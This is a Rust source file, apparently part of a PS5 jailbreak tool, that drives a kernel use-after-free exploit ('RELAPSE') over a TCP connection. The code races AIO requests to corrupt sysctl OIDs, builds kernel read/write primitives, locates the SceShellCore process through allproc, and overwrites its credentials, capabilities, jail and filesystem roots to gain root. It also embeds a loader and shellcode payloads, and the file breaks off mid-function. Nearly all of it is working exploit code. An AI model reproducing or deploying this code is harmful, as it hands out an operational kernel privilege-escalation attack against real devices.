use std::io::{Read, Write};
use std::net::TcpStream;
use std::time::{Duration, Instant};

use anyhow::{bail, Result};
use tracing::{debug, error, info, warn};

use crate::firmware::KernelOffsets;
use crate::rop::{
    wrap, JB_ATTR, N_OFF_CONN_FD, PROC_P_DYNLIB, PROC_P_FD, PROC_P_PID, PROC_P_UCRED,
    UCRED_CR_NGROUPS, UCRED_CR_PRISON, UCRED_CR_RGID, UCRED_CR_RUID, UCRED_CR_SCECAPS0,
    UCRED_CR_SCECAPS1, UCRED_CR_SVGID, UCRED_CR_SVUID, UCRED_CR_UID,
};

use super::offsets::{RelapseOffsets, RelapseTune};
use super::stages::{ChainDest, RelapseStages};
use crate::firmware::Firmware;

const RELOAD_SIZE: u64 = 0x7000;
const POST_RETURN_REPAIR_OFFSET: u64 = 0x2000;
const PAGE_SIZE: u64 = 0x4000;

const ELFLDR_BIN: &[u8] = include_bytes!("../../../external/elfldr-ps5.elf");
const POST_ESC_BIN: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/post_esc_nkexp.bin"));
const REPAIR_BIN: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/post_return_repair.bin"));

include!(concat!(env!("OUT_DIR"), "/mega3_offset.rs"));
include!(concat!(env!("OUT_DIR"), "/post_return_repair_offset.rs"));

pub fn recv_exact(conn: &mut TcpStream, n: usize, timeout_secs: u64) -> Vec<u8> {
    conn.set_read_timeout(Some(Duration::from_secs(timeout_secs)))
        .ok();
    let mut buf = vec![0u8; n];
    let mut total = 0;
    while total < n {
        match conn.read(&mut buf[total..]) {
            Ok(0) => break,
            Ok(k) => total += k,
            Err(_) => break,
        }
    }
    buf.truncate(total);
    buf
}

fn u32_at(data: &[u8], off: usize) -> u32 {
    if off + 4 > data.len() {
        return 0;
    }
    u32::from_le_bytes(data[off..off + 4].try_into().unwrap())
}

fn u64_at(data: &[u8], off: usize) -> u64 {
    if off + 8 > data.len() {
        return 0;
    }
    u64::from_le_bytes(data[off..off + 8].try_into().unwrap())
}

fn i32_at(data: &[u8], off: usize) -> i32 {
    if off + 4 > data.len() {
        return 0;
    }
    i32::from_le_bytes(data[off..off + 4].try_into().unwrap())
}

fn pad16(len: usize) -> usize {
    (len + 0xF) & !0xF
}

fn segment_valid_for_kstuff(addr: u64, size: u64) -> bool {
    (0x10000..0x800000000000).contains(&addr) && (6..0x800000000000 - addr).contains(&size)
}

fn pack_post_return_repair_args(
    read_ptr: u64,
    write_ptr: u64,
    fds: [i32; 4],
    segment_addr_field: u64,
    original_addr: u64,
    segment_size_field: u64,
    original_size: u64,
) -> Vec<u8> {
    let mut buf = Vec::with_capacity(0x48);
    buf.extend_from_slice(&read_ptr.to_le_bytes());
    buf.extend_from_slice(&write_ptr.to_le_bytes());
    for fd in fds {
        buf.extend_from_slice(&fd.to_le_bytes());
    }
    buf.extend_from_slice(&segment_addr_field.to_le_bytes());
    buf.extend_from_slice(&original_addr.to_le_bytes());
    buf.extend_from_slice(&segment_size_field.to_le_bytes());
    buf.extend_from_slice(&original_size.to_le_bytes());
    buf.extend_from_slice(&(-1i32).to_le_bytes());
    buf.extend_from_slice(&0u32.to_le_bytes());
    buf.extend_from_slice(&0u64.to_le_bytes());
    buf.extend_from_slice(&0u64.to_le_bytes());
    buf
}

pub struct OrchestratorConfig {
    pub n: u64,
    pub lc: u64,
    pub lk_base: u64,
    pub kernel_base: u64,
    pub fw: Firmware,
    pub ko: KernelOffsets,
    pub ro: RelapseOffsets,
    pub spray_mode: Option<String>,
    pub buf_data_off: Option<u64>,
}

pub struct RelapseOrchestrator {
    pub conn: TcpStream,
    pub stages: RelapseStages,
    pub ko: KernelOffsets,
    pub buf: u64,
    pub diag: bool,
    window_high: u32,
}

impl RelapseOrchestrator {
    pub fn new(conn: TcpStream, cfg: OrchestratorConfig) -> Result<Self> {
        let mut tune = RelapseTune::default();
        if let Some(mode) = &cfg.spray_mode {
            tune.spray_mode = mode.clone();
        }

        let required =
            ((cfg.ro.oid_original_kind >> 24) - (cfg.ro.oid_writable_kind >> 24)) as usize;
        let min_waiters = required + 2;
        if tune.waiters < min_waiters {
            tune.waiters = min_waiters;
        }
        if required > 1 && tune.spray_mode == "aio" {
            tune.spray_mode = "sendmsg".to_string();
        }

        let buf_off = cfg.buf_data_off.unwrap_or(cfg.fw.sn.buf_recv);
        let buf = cfg.n + buf_off;

        let stages = RelapseStages {
            n: cfg.n,
            lc: cfg.lc,
            lk: cfg.lk_base,
            kbase: cfg.kernel_base,
            fw: cfg.fw,
            ro: cfg.ro,
            tune,
            scratch: buf + 0x2000,
            conn_fd_loc: cfg.n + N_OFF_CONN_FD,
            reload_size: RELOAD_SIZE,
            diag: false,
            chain_a: cfg.n + buf_off + 0x7E90,
            chain_b: cfg.n + buf_off + 0x41E90,
            next_dest: ChainDest::B,
            spray_fd: None,
        };

        Ok(Self {
            conn,
            stages,
            ko: cfg.ko,
            buf,
            diag: false,
            window_high: 0xFFFFFFFF,
        })
    }

    fn send_chain(&mut self, chain_bytes: &[u8], read_marker: Option<bool>) {
        let dest = self.stages.cur_dest();
        let mut payload = wrap(chain_bytes, dest);
        if payload.len() > RELOAD_SIZE as usize {
            error!(len = payload.len(), max = RELOAD_SIZE, "Chain too large");
        }
        payload.resize(RELOAD_SIZE as usize, 0);

        if let Err(e) = self.conn.set_nodelay(true) {
            debug!("TCP_NODELAY failed: {e}");
        }

        if self.diag {
            debug!(
                chain_len = chain_bytes.len(),
                dest = format_args!("0x{dest:x}"),
                fd_slot = format_args!("0x{:x}", self.stages.conn_fd_loc),
                "SEND chain"
            );
        }

        if let Err(e) = self.conn.write_all(&payload) {
            error!("Chain send failed: {e}");
        }

        self.stages.next_dest = match self.stages.next_dest {
            ChainDest::B => ChainDest::A,
            ChainDest::A => ChainDest::B,
        };

        let do_read = read_marker.unwrap_or(self.diag);
        if do_read {
            let tag = recv_exact(&mut self.conn, 8, 4);
            if tag.len() == 8 {
                debug!(tag = ?&tag, "Stage marker");
            } else {
                warn!(
                    len = tag.len(),
                    "No stage marker — chain did not reach entry"
                );
            }
        }
    }

    fn park_current_chain(&mut self) {
        let chain = self.stages.stage_park();
        self.send_chain(&chain, None);
    }

    fn abort_relocation(&mut self, reason: &str) -> anyhow::Error {
        let _ = self.conn.write_all(&self.stages.chain_a.to_le_bytes());
        self.park_current_chain();
        anyhow::anyhow!("{reason}")
    }

    fn relocate_workarea(&mut self) -> Result<()> {
        if self.stages.next_dest != ChainDest::B {
            bail!("work-area relocation must be the first stage");
        }

        let size = 0x20000u64;
        let chain = self.stages.stage_relocate_workarea(size);
        self.send_chain(&chain, None);

        if self.diag {
            let cp = recv_exact(&mut self.conn, 8, 4);
            debug!(checkpoint = ?&cp, "relocate");
        }

        let reply = recv_exact(&mut self.conn, 8, 45);
        if reply.len() != 8 {
            return Err(
                self.abort_relocation(&format!("work-area mmap returned {} bytes", reply.len()))
            );
        }

        let base = u64_at(&reply, 0);
        let valid = 0x10000 <= base && base < (1u64 << 47) - size && base % 0x4000 == 0;
        if !valid {
            return Err(
                self.abort_relocation(&format!("work-area mmap failed/invalid: 0x{base:x}"))
            );
        }

        if self.diag {
            let cp = recv_exact(&mut self.conn, 8, 4);
            debug!(checkpoint = ?&cp, "post-mmap");
        }

        let selected = base + 0x4000;
        self.conn.write_all(&selected.to_le_bytes())?;

        if self.diag {
            for _ in 0..3 {
                let cp = recv_exact(&mut self.conn, 8, 4);
                debug!(checkpoint = ?&cp, "select");
            }
        }

        self.stages.scratch = base + 0x1000;
        self.stages.chain_a = selected;
        self.stages.chain_b = base + 0x10000;
        info!(
            base = format_args!("0x{base:x}"),
            scratch = format_args!("0x{:x}", self.stages.scratch),
            chain_a = format_args!("0x{:x}", self.stages.chain_a),
            chain_b = format_args!("0x{:x}", self.stages.chain_b),
            "Work area mapped"
        );

        let new_fd_loc = base + 0x3000;
        let chain = self.stages.stage_copy_conn_fd(new_fd_loc);
        self.send_chain(&chain, None);
        let ack = recv_exact(&mut self.conn, 8, 45);
        if ack.len() != 8 {
            self.park_current_chain();
            bail!("copied TCP fd invalid: short read");
        }
        let fd_val = u64_at(&ack, 0);
        if fd_val <= 2 || fd_val >= 0x100000 {
            self.park_current_chain();
            bail!("copied TCP fd invalid: 0x{fd_val:x}");
        }
        self.stages.conn_fd_loc = new_fd_loc;
        info!(
            fd_loc = format_args!("0x{new_fd_loc:x}"),
            fd = fd_val,
            "TCP fd copied"
        );

        Ok(())
    }

    // ── Kernel R/W primitives ──

    fn set_window_high(&mut self, hi: u32) {
        if hi == self.window_high {
            return;
        }
        let chain = self.stages.stage_kwrite32_oidc(hi);
        self.send_chain(&chain, None);
        recv_exact(&mut self.conn, 1, 45);
        self.window_high = hi;
    }

    #[allow(dead_code)]
    fn kwrite32(&mut self, addr: u64, val: u32) {
        self.set_window_high(((addr >> 32) & 0xFFFFFFFF) as u32);
        let chain = self.stages.stage_kwrite32(addr, val);
        self.send_chain(&chain, None);
        recv_exact(&mut self.conn, 1, 45);
    }

    fn kwrite32_batch_rw(&mut self, writes: &[(u64, u32)]) {
        if writes.is_empty() {
            return;
        }
        self.set_window_high(((writes[0].0 >> 32) & 0xFFFFFFFF) as u32);
        let chain = self.stages.stage_kwrite32_batch(writes);
        self.send_chain(&chain, None);
        recv_exact(&mut self.conn, 1, 45);
    }

    fn kread32_batch(&mut self, addrs: &[u64]) -> Vec<u32> {
        if addrs.is_empty() {
            return Vec::new();
        }
        self.set_window_high(((addrs[0] >> 32) & 0xFFFFFFFF) as u32);
        let chain = self.stages.stage_kread_batch(addrs);
        self.send_chain(&chain, None);
        let data = recv_exact(&mut self.conn, addrs.len() * 8, 45);
        (0..addrs.len()).map(|i| u32_at(&data, i * 8)).collect()
    }

    fn kread64(&mut self, addr: u64) -> u64 {
        let vals = self.kread32_batch(&[addr, addr + 4]);
        (vals[0] as u64) | ((vals[1] as u64) << 32)
    }

    fn kread64_batch(&mut self, addrs: &[u64]) -> Vec<u64> {
        let flat: Vec<u64> = addrs.iter().flat_map(|&a| [a, a + 4]).collect();
        let vals = self.kread32_batch(&flat);
        (0..addrs.len())
            .map(|i| (vals[i * 2] as u64) | ((vals[i * 2 + 1] as u64) << 32))
            .collect()
    }

    // ── UAF helpers ──

    fn claim_fresh_group(&mut self, aio_fds: &mut Vec<u32>) -> (Vec<u32>, usize) {
        let waiter_count = self.stages.tune.waiters;
        let mut all_ids = Vec::new();
        let n_batches = waiter_count.div_ceil(4) + 1;

        for bi in 0..n_batches {
            let chain = self.stages.stage_setup_batch(bi + 100, 4);
            self.send_chain(&chain, None);
            let hdr = recv_exact(&mut self.conn, 4, 45);
            let n = u32_at(&hdr, 0) as usize;
            let ids_data = recv_exact(&mut self.conn, n * 4, 45);
            let _states = recv_exact(&mut self.conn, n * 4, 45);
            let pairs_data = recv_exact(&mut self.conn, n * 8, 45);
            for j in 0..n {
                all_ids.push(u32_at(&ids_data, j * 4));
                aio_fds.push(u32_at(&pairs_data, j * 8));
                aio_fds.push(u32_at(&pairs_data, j * 8 + 4));
            }
            if all_ids.len() >= waiter_count {
                break;
            }
        }

        let group_count = all_ids.len().min(waiter_count);
        all_ids.truncate(group_count);
        (all_ids, group_count)
    }

    fn steer_window(&mut self, group_ids: &[u8], group_count: usize) -> bool {
        let ro = self.stages.ro.clone();
        let chain = self.stages.stage_race_load(
            group_ids,
            group_count,
            ro.oid_a.arg1_byte1,
            ro.oid_b.visible,
        );
        self.send_chain(&chain, None);
        recv_exact(&mut self.conn, 4, 45);

        let chain = self.stages.stage_race_fire(group_count, false);
        self.send_chain(&chain, None);
        let rv_data = recv_exact(&mut self.conn, 8, 45);
        let wait_rv = i32_at(&rv_data, 0);
        let states = recv_exact(&mut self.conn, group_count * 4, 45);
        info!(wait_rv, "steer race: multi_wait");

        let first_pending = (0..group_count).find(|&i| u32_at(&states, i * 4) & 0xFFFF == 1);
        let first_pending = match first_pending {
            Some(i) => i,
            None => return false,
        };

        let chain = self
            .stages
            .stage_cancel_read(group_ids, first_pending, "kern.smp.cpus");
        self.send_chain(&chain, None);
        let data = recv_exact(&mut self.conn, 8, 45);
        let read_val = u32_at(&data, 4);
        let expected = (self.stages.kbase + ro.oid_b.arg1_value) as u32;
        info!(
            rv = i32_at(&data, 0),
            val = format_args!("0x{read_val:x}"),
            expected = format_args!("0x{expected:x}"),
            "steer verify"
        );
        read_val == expected
    }

    fn arm_oid(
        &mut self,
        tag: &str,
        group_ids: &[u8],
        group_count: usize,
        target1_rva: u64,
        target2_rva: u64,
        sysctl_name: &str,
    ) -> bool {
        const TEST_VAL: u32 = 0x41414141;
        let ro = self.stages.ro.clone();
        let required_decrements =
            ((ro.oid_original_kind >> 24) - (ro.oid_writable_kind >> 24)) as usize;

        if group_count.saturating_sub(2) < required_decrements {
            error!(
                tag,
                need = required_decrements,
                have = group_count.saturating_sub(2),
                "Not enough cancel heads"
            );
            return false;
        }

        let use_sendmsg =
            self.stages.tune.spray_mode == "sendmsg" && self.stages.spray_fd.is_some();
        if use_sendmsg {
            info!(tag, fd = ?self.stages.spray_fd, "using sendmsg spray");
        }

        let max_attempts = if required_decrements > 1 { 15 } else { 5 };

        for attempt in 0..max_attempts {
            info!(tag, attempt = attempt + 1, max_attempts, "arm attempt");

            let chain = self.stages.stage_write_test(sysctl_name, TEST_VAL);
            self.send_chain(&chain, None);
            let data = recv_exact(&mut self.conn, 12, 45);
            let orig = u32_at(&data, 0);
            let readback = u32_at(&data, 4);

            if readback == TEST_VAL {
                info!(tag, "Already writable!");
                let chain = self.stages.stage_write_test(sysctl_name, orig);
                self.send_chain(&chain, None);
                recv_exact(&mut self.conn, 12, 45);
                return true;
            }

            let chain =
                self.stages
                    .stage_race_load(group_ids, group_count, target1_rva, target2_rva);
            self.send_chain(&chain, None);
            recv_exact(&mut self.conn, 4, 45);

            if use_sendmsg {
                let mutex_kaddr = self.stages.kbase + ro.node_mutex;
                let target_kaddr = self.stages.kbase + target2_rva;
                let num_reqs = self.stages.tune.requests;
                let heads = group_count.saturating_sub(1);
                for ci in 1..heads {
                    let spray_fd = self.stages.spray_fd.unwrap_or(0);
                    let chain = self.stages.stage_race_fire_spray_and_test(
                        &super::stages::SprayTestParams {
                            group_count,
                            group_ids_data: group_ids,
                            cancel_index: ci,
                            spray_fd,
                            target_kaddr,
                            mutex_kaddr,
                            name: sysctl_name,
                            num_reqs,
                            test_value: TEST_VAL,
                            spray_count: 0x100,
                        },
                    );
                    self.send_chain(&chain, None);
                    let data = recv_exact(&mut self.conn, 12, 45);
                    let orig = u32_at(&data, 0);
                    let readback = u32_at(&data, 4);
                    info!(
                        ci,
                        orig = format_args!("0x{orig:x}"),
                        readback = format_args!("0x{readback:x}")
                    );

                    if readback == TEST_VAL {
                        info!(ci, "WRITABLE!");
                        let chain = self.stages.stage_write_test(sysctl_name, orig);
                        self.send_chain(&chain, None);
                        recv_exact(&mut self.conn, 12, 45);
                        return true;
                    }
                }
                continue;
            }

            let chain = self.stages.stage_race_fire(group_count, false);
            self.send_chain(&chain, None);
            let rv_data = recv_exact(&mut self.conn, 8, 45);
            let _wait_rv = i32_at(&rv_data, 0);
            let states = recv_exact(&mut self.conn, group_count * 4, 45);

            let mut first_pending: Option<usize> = None;
            let mut state_summary = Vec::new();
            for i in 0..group_count {
                let st = u32_at(&states, i * 4) & 0xFFFF;
                state_summary.push(st);
                if first_pending.is_none() && (st == 1 || st == 2) {
                    first_pending = Some(i);
                }
            }

            let first_pending = match first_pending {
                Some(fp) => fp,
                None => continue,
            };

            let heads = group_count.saturating_sub(1);
            for ci in 0..heads {
                if ci == first_pending {
                    continue;
                }
                let chain = self
                    .stages
                    .stage_cancel_and_test(group_ids, ci, sysctl_name, TEST_VAL);
                self.send_chain(&chain, None);
                let data = recv_exact(&mut self.conn, 12, 45);
                let orig = u32_at(&data, 0);
                let readback = u32_at(&data, 4);
                info!(
                    ci,
                    orig = format_args!("0x{orig:x}"),
                    readback = format_args!("0x{readback:x}")
                );

                if readback == TEST_VAL {
                    info!(ci, "WRITABLE!");
                    let chain = self.stages.stage_write_test(sysctl_name, orig);
                    self.send_chain(&chain, None);
                    recv_exact(&mut self.conn, 12, 45);
                    return true;
                }
            }
        }

        false
    }

    // ── Main entry point ──

    pub fn run(&mut self, diag: bool, smoketest: bool) -> Result<bool> {
        self.diag = diag;
        self.stages.diag = diag;

        info!(
            fw = %self.stages.fw.version,
            kbase = format_args!("0x{:x}", self.stages.kbase),
            diag,
            "RELAPSE: AIO multi-wait mode-0 UAF"
        );

        match self.run_inner(smoketest) {
            Ok(success) => Ok(success),
            Err(e) => {
                error!("Exploit error: {e}");
                let chain = self.stages.stage_done("CLEANUP", true);
                self.send_chain(&chain, None);
                Ok(false)
            }
        }
    }

    fn run_inner(&mut self, smoketest: bool) -> Result<bool> {
        self.relocate_workarea()?;
        if smoketest {
            return self.run_diag();
        }
        self.run_exploit()
    }

    fn run_diag(&mut self) -> Result<bool> {
        let tests = ["ping", "socketpair", "aio_submit", "aio_poll", "setup_mini"];
        for test in tests {
            let chain = self.stages.stage_diag(test);
            info!(test, "diag");
            self.send_chain(&chain, None);
            let data = recv_exact(&mut self.conn, 8, 15);
            if data.len() < 8 {
                warn!(test, "FAIL");
                let chain = self.stages.stage_done(&format!("DIAG FAIL: {test}"), true);
                self.send_chain(&chain, None);
                return Ok(false);
            }
            info!(
                test,
                a = format_args!("0x{:08x}", u32_at(&data, 0)),
                b = format_args!("0x{:08x}", u32_at(&data, 4)),
                "OK"
            );
        }
        let chain = self.stages.stage_done("DIAG ALL OK", true);
        self.send_chain(&chain, None);
        Ok(true)
    }

    fn run_exploit(&mut self) -> Result<bool> {
        let t0 = Instant::now();
        let mut phase_t = Instant::now();

        macro_rules! phase {
            ($name:expr) => {{
                let now = Instant::now();
                let elapsed = now.duration_since(phase_t).as_secs_f64();
                info!(elapsed = format_args!("{elapsed:.2}s"), $name);
                #[allow(unused_assignments)]
                {
                    phase_t = now;
                }
            }};
        }

        // ── Payload binaries (embedded at compile time) ──
        let elfldr_bin = ELFLDR_BIN;
        let post_esc_bin = POST_ESC_BIN;
        let repair_bin = REPAIR_BIN;
        let sc_min_pages =
            PAGE_SIZE.max((post_esc_bin.len() as u64 + POST_RETURN_REPAIR_OFFSET + 0xFFF) & !0xFFF);

        if post_esc_bin.len() as u64 >= POST_RETURN_REPAIR_OFFSET
            || POST_RETURN_REPAIR_OFFSET + repair_bin.len() as u64 > sc_min_pages
        {
            bail!("repair shellcode overlaps post_esc or JIT mapping");
        }

        // ── Park AIO workers ──
        let mut aio_fds: Vec<u32> = Vec::new();
        let n_workers = 2u32;
        let chain = self.stages.stage_park_workers(0, n_workers);
        self.send_chain(&chain, None);
        recv_exact(&mut self.conn, 4, 45);
        let park_pair = recv_exact(&mut self.conn, 8, 45);
        aio_fds.push(u32_at(&park_pair, 0));
        aio_fds.push(u32_at(&park_pair, 4));
        info!(n_workers, "Workers parked");
        phase!("park_workers");

        // ── Setup AIO requests ──
        let waiter_count = self.stages.tune.waiters;
        let setup_batches = waiter_count.div_ceil(4);
        let mut all_ids: Vec<u32> = Vec::new();

        for bi in 0..setup_batches {
            let n_per_batch = 4.min(waiter_count - bi * 4);
            let chain = self.stages.stage_setup_batch(bi, n_per_batch);
            self.send_chain(&chain, None);
            let hdr = recv_exact(&mut self.conn, 4, 45);
            let n = u32_at(&hdr, 0) as usize;
            let ids_data = recv_exact(&mut self.conn, n * 4, 45);
            let states_data = recv_exact(&mut self.conn, n * 4, 45);
            let pairs_data = recv_exact(&mut self.conn, n * 8, 45);
            for i in 0..n {
                let state = u32_at(&states_data, i * 4) & 0xFFFF;
                if state == 1 || state == 2 {
                    all_ids.push(u32_at(&ids_data, i * 4));
                }
                aio_fds.push(u32_at(&pairs_data, i * 8));
                aio_fds.push(u32_at(&pairs_data, i * 8 + 4));
            }
            info!(batch = bi, pending = all_ids.len());
        }
        phase!("setup_batches");

        if all_ids.len() < waiter_count {
            let chain = self.stages.stage_done("SETUP FAIL", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }

        let group_count = all_ids.len().min(waiter_count);
        let group_ids: Vec<u8> = all_ids[..group_count]
            .iter()
            .flat_map(|id| id.to_le_bytes())
            .collect();

        // ── Setup sendmsg spray (if needed) ──
        if self.stages.tune.spray_mode == "sendmsg" {
            self.stages.tune.requests = group_count.min(17);
            let chain = self.stages.stage_pin_cpu(9);
            self.send_chain(&chain, None);
            phase!("pin_cpu");
            self.stages.spray_fd = Some(0);
            info!(fd = 0, "Sendmsg spray (intentional EBADF)");
            phase!("spray_socket");
        }

        // ── Arm OID A ──
        let ro = self.stages.ro.clone();
        let success = self.arm_oid(
            "arm_a",
            &group_ids,
            group_count,
            ro.oid_a.dead_sink,
            ro.oid_a.kind_byte3,
            "kern.smp.cpus",
        );
        if !success {
            let chain = self.stages.stage_done("ARM A FAIL", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }
        info!("OID A armed (kern.smp.cpus writable)");
        phase!("arm_a");

        // ── Steer OID A ──
        info!("Steering OID A window...");
        let (steer_ids, steer_count) = self.claim_fresh_group(&mut aio_fds);
        let steer_ids_bytes: Vec<u8> = steer_ids.iter().flat_map(|id| id.to_le_bytes()).collect();
        let steer_ok = self.steer_window(&steer_ids_bytes, steer_count);
        if !steer_ok {
            let chain = self.stages.stage_done("STEER FAIL", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }
        info!("OID A steered -> writes to OID B arg1");
        phase!("steer");

        // ── Arm OID B ──
        info!("Arming OID B (kern.smp.maxcpus)...");
        let (arm_b_ids, arm_b_count) = self.claim_fresh_group(&mut aio_fds);
        let arm_b_bytes: Vec<u8> = arm_b_ids.iter().flat_map(|id| id.to_le_bytes()).collect();
        let success_b = self.arm_oid(
            "arm_b",
            &arm_b_bytes,
            arm_b_count,
            ro.oid_a.dead_sink,
            ro.oid_b.kind_byte3,
            "kern.smp.maxcpus",
        );
        if !success_b {
            let chain = self.stages.stage_done("ARM B FAIL", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }
        info!("OID B armed (kern.smp.maxcpus writable)");
        phase!("arm_b");

        if self.stages.tune.spray_mode == "sendmsg" {
            let chain = self.stages.stage_unpin_cpu();
            self.send_chain(&chain, None);
            phase!("unpin_cpu");
        }

        let mut cleanup_ids: Vec<u32> = all_ids.clone();
        cleanup_ids.extend_from_slice(&steer_ids[..steer_count]);
        cleanup_ids.extend_from_slice(&arm_b_ids[..arm_b_count]);
        let mut valid_aio_fds: Vec<u32> = aio_fds
            .iter()
            .copied()
            .filter(|&fd| fd > 0 && fd < 0x10000)
            .collect();
        valid_aio_fds.sort();
        valid_aio_fds.dedup();

        // ── Prepare OID C (high-writer) ──
        let oid_c_kind_addr = self.stages.kbase + ro.oid_c.kind;
        let oid_c_arg1_addr = self.stages.kbase + ro.oid_c.arg1;
        let oid_b_arg1_hi_addr = self.stages.kbase + ro.oid_b.arg1 + 4;

        info!("Preparing OID C (high-writer)...");
        self.kwrite32_batch_rw(&[
            (oid_c_kind_addr, ro.oid_writable_kind),
            (oid_c_arg1_addr, (oid_b_arg1_hi_addr & 0xFFFFFFFF) as u32),
            (
                oid_c_arg1_addr + 4,
                ((oid_b_arg1_hi_addr >> 32) & 0xFFFFFFFF) as u32,
            ),
        ]);
        info!(
            target = format_args!("0x{oid_b_arg1_hi_addr:x}"),
            "OID C ready"
        );
        phase!("oid_c_prep");

        // ── Save OID values + read kernel globals ──
        let allproc_sym = self.stages.kbase + self.ko.allproc;
        let bulk = self.kread32_batch(&[
            self.stages.kbase + ro.oid_a.arg1,
            self.stages.kbase + ro.oid_a.arg1 + 4,
            self.stages.kbase + ro.oid_b.arg1,
            self.stages.kbase + ro.oid_b.arg1 + 4,
            oid_c_arg1_addr,
            oid_c_arg1_addr + 4,
            allproc_sym,
            allproc_sym + 4,
        ]);
        let saved_oid_a_arg1 = [bulk[0], bulk[1]];
        let saved_oid_b_arg1 = [bulk[2], bulk[3]];
        let saved_oid_c_arg1 = [bulk[4], bulk[5]];
        let allproc_head = (bulk[6] as u64) | ((bulk[7] as u64) << 32);
        phase!("oid_saves+globals");
        info!(allproc = format_args!("0x{allproc_head:x}"));

        // ── Find our process ──
        info!("Finding SceShellCore process...");
        let chain = self.stages.stage_getpid();
        self.send_chain(&chain, None);
        let pid_data = recv_exact(&mut self.conn, 8, 45);
        let our_pid = u32_at(&pid_data, 0);
        info!(pid = our_pid);

        let mut proc_addr = allproc_head;
        let mut found_proc: Option<u64> = None;
        let mut hops = 0u32;
        for hop in 0..200u32 {
            let vals = self.kread32_batch(&[proc_addr + PROC_P_PID, proc_addr, proc_addr + 4]);
            if vals[0] == our_pid {
                found_proc = Some(proc_addr);
                hops = hop + 1;
                break;
            }
            let next_proc = (vals[1] as u64) | ((vals[2] as u64) << 32);
            if next_proc == 0 || next_proc == allproc_head {
                break;
            }
            proc_addr = next_proc;
        }

        let found_proc = match found_proc {
            Some(p) => p,
            None => {
                let chain = self.stages.stage_done("PROC NOT FOUND", true);
                self.send_chain(&chain, None);
                return Ok(false);
            }
        };
        info!(proc = format_args!("0x{found_proc:x}"), hops, "Found proc");

        let fields = self.kread64_batch(&[
            found_proc + PROC_P_UCRED,
            found_proc + PROC_P_FD,
            found_proc + PROC_P_DYNLIB,
        ]);
        let ucred = fields[0];
        let fd_ptr = fields[1];
        let dynlib = fields[2];
        let rootvnode = self.kread64(fd_ptr + ro.filedesc.rdir);
        phase!("allproc_walk");
        info!(
            ucred = format_args!("0x{ucred:x}"),
            fd = format_args!("0x{fd_ptr:x}"),
            rootvnode = format_args!("0x{rootvnode:x}"),
        );

        // ── Escalate privileges ──
        info!("Escalating privileges...");

        let ucred_reads = self.kread32_batch(&[
            ucred + UCRED_CR_UID,
            ucred + UCRED_CR_RUID,
            ucred + UCRED_CR_SVUID,
            ucred + UCRED_CR_NGROUPS,
            ucred + UCRED_CR_RGID,
            ucred + UCRED_CR_SVGID,
            ucred + UCRED_CR_SCECAPS0,
            ucred + UCRED_CR_SCECAPS0 + 4,
            ucred + UCRED_CR_SCECAPS1,
            ucred + UCRED_CR_SCECAPS1 + 4,
            ucred + UCRED_CR_PRISON,
            ucred + UCRED_CR_PRISON + 4,
            ucred + 0x80,
        ]);
        let prison0 = (ucred_reads[10] as u64) | ((ucred_reads[11] as u64) << 32);
        let new_attrs = (ucred_reads[12] & 0x00FFFFFF) | (JB_ATTR << 24);

        let dynlib_eboot = self.kread64(dynlib + ro.dynlib.eboot);
        let eboot_segs = self.kread64(dynlib_eboot + ro.dynlib.segments);
        let dl = &ro.dynlib;
        let seg_vals = self.kread64_batch(&[eboot_segs + dl.seg_addr, eboot_segs + dl.seg_size]);
        let orig_seg_addr = seg_vals[0];
        let orig_seg_size = seg_vals[1];

        info!(
            addr = format_args!("0x{orig_seg_addr:x}"),
            size = format_args!("0x{orig_seg_size:x}"),
            "ShellCore segment0"
        );

        if !segment_valid_for_kstuff(orig_seg_addr, orig_seg_size) {
            warn!("ShellCore segment0 invalid for kstuff; reboot PS5 first");
            let chain = self
                .stages
                .stage_done("INVALID STOCK SHELLCORE SEGMENT", true);
            self.send_chain(&chain, None);
            return Ok(false);
        }

        let mut ucred_writes: Vec<(u64, u32)> = vec![
            (ucred + UCRED_CR_UID, 0),
            (ucred + UCRED_CR_RUID, 0),
            (ucred + UCRED_CR_SVUID, 0),
            (ucred + UCRED_CR_NGROUPS, 1),
            (ucred + UCRED_CR_RGID, 0),
            (ucred + UCRED_CR_SVGID, 0),
            (ucred + UCRED_CR_SCECAPS0, 0xFFFFFFFF),
            (ucred + UCRED_CR_SCECAPS0 + 4, 0xFFFFFFFF),
            (ucred + UCRED_CR_SCECAPS1, 0xFFFFFFFF),
            (ucred + UCRED_CR_SCECAPS1 + 4, 0xFFFFFFFF),
            (ucred + 0x80, new_attrs),
        ];
        ucred_writes.push((ucred + UCRED_CR_PRISON, (prison0 & 0xFFFFFFFF) as u32));
        ucred_writes.push((
            ucred + UCRED_CR_PRISON + 4,
            ((prison0 >> 32) & 0xFFFFFFFF) as u32,
        ));
        self.kwrite32_batch_rw(&ucred_writes);
        info!("UIDs + prison + caps + attrs");

        let fd_writes: Vec<(u64, u32)> = vec![
            (fd_ptr + ro.filedesc.cdir, (rootvnode & 0xFFFFFFFF) as u32),
            (
                fd_ptr + ro.filedesc.cdir + 4,
                ((rootvnode >> 32) & 0xFFFFFFFF) as u32,
            ),
            (fd_ptr + ro.filedesc.rdir, (rootvnode & 0xFFFFFFFF) as u32),
            (
                fd_ptr + ro.filedesc.rdir + 4,
                ((rootvnode >> 32) & 0xFFFFFFFF) as u32,
            ),
            (fd_ptr + ro.filedesc.jdir, 0),
            (fd_ptr + ro.filedesc.jdir + 4, 0),
        ];
        self.kwrite32_batch_rw(&fd_writes);
        info!("Filesystem roots set");

        let dynlib_writes: Vec<(u64, u32)> = vec![
            (dynlib + dl.syscall_start, 0),
            (dynlib + dl.syscall_start + 4, 0),
            (dynlib + dl.syscall_end, 0xFFFFFFFF),
            (dynlib + dl.syscall_end + 4, 0xFFFFFFFF),
            (dynlib + dl.status, 0),
        ];
        self.kwrite32_batch_rw(&dynlib_writes);

        let seg_writes: Vec<(u64, u32)> = vec![
            (eboot_segs + dl.seg_addr, 0),
            (eboot_segs + dl.seg_addr + 4, 0),
            (eboot_segs + dl.seg_size, 0xFFFFFFFF),
            (eboot_segs + dl.seg_size + 4, 0xFFFFFFFF),
        ];
        self.kwrite32_batch_rw(&seg_writes);
        info!("Dynlib + eboot patched");
        info!("Privilege escalation complete!");
        phase!("priv_esc");

        // ── Create + cross pipes (sysctl R/W) ──
        const FDS: u64 = 0x30;
